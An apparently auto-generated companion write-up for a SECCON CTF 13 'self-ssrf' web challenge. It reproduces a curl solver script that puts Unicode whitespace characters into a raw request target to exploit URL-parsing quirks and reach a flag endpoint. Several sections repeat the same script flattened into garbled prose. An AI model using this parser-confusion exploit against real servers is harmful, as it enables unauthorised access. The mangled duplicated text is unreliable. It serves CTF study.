# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2127A1F893807EA1`
> Repository: jesusgavancho/my-ctf-challenges
> Original path: challenges/202411_SECCON_CTF_13_Quals/web/self-ssrf/solver/exploit.sh
> Source: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202411_SECCON_CTF_13_Quals/web/self-ssrf/solver/exploit.sh
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** My CTF Challenges
**Difficulty:** 

## Description

!/usr/bin/env bash curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\u00a0")" curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "http://${SECCON_HOST:-localhost}:3000/ssrf?flag\u2000")" ref: https://github.com/pillarjs/parseurl/blob/1.3.3/index.js#L95-L142 https://github.com/oven-sh/bun/blob/bun-v1.1.36/src/node-fallbacks/url.js#L166-L168

## Concept

!/usr/bin/env bash curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\u00a0")" curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "http://${SECCON_HOST:-localhost}:3000/ssrf?flag\u2000")" ref: https://github.com/pillarjs/parseurl/blob/1.3.3/index.js#L95-L142 https://github.com/oven-sh/bun/blob/bun-v1.1.36/src/node-fallbacks/url.js#L166-L168

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- web_exploitation
- Node.js

## Tools

curl

## Phases

### analysis: Review the documented script

!/usr/bin/env bash curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\u00a0")" curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "http://${SECCON_HOST:-localhost}:3000/ssrf?flag\u2000")" ref: https://github.com/pillarjs/parseurl/blob/1.3.3/index.js#L95-L142 https://github.com/oven-sh/bun/blob/bun-v1.1.36/src/node-fallbacks/url.js#L166-L168

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```bash
#!/usr/bin/env bash

# curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\u00a0")"
curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "/ssrf?flag\ufeff")"
# curl "http://${SECCON_HOST:-localhost}:3000" --request-target "$(echo -en "http://${SECCON_HOST:-localhost}:3000/ssrf?flag\u2000")"

# ref:
# https://github.com/pillarjs/parseurl/blob/1.3.3/index.js#L95-L142
# https://github.com/oven-sh/bun/blob/bun-v1.1.36/src/node-fallbacks/url.js#L166-L168
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `jesusgavancho/my-ctf-challenges`
- Path: `challenges/202411_SECCON_CTF_13_Quals/web/self-ssrf/solver/exploit.sh`
- Commit: `325bbde6aaf1b2b2d07f3ddedf734094af81ec94`
- URL: https://github.com/jesusgavancho/my-ctf-challenges/blob/325bbde6aaf1b2b2d07f3ddedf734094af81ec94/challenges/202411_SECCON_CTF_13_Quals/web/self-ssrf/solver/exploit.sh

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
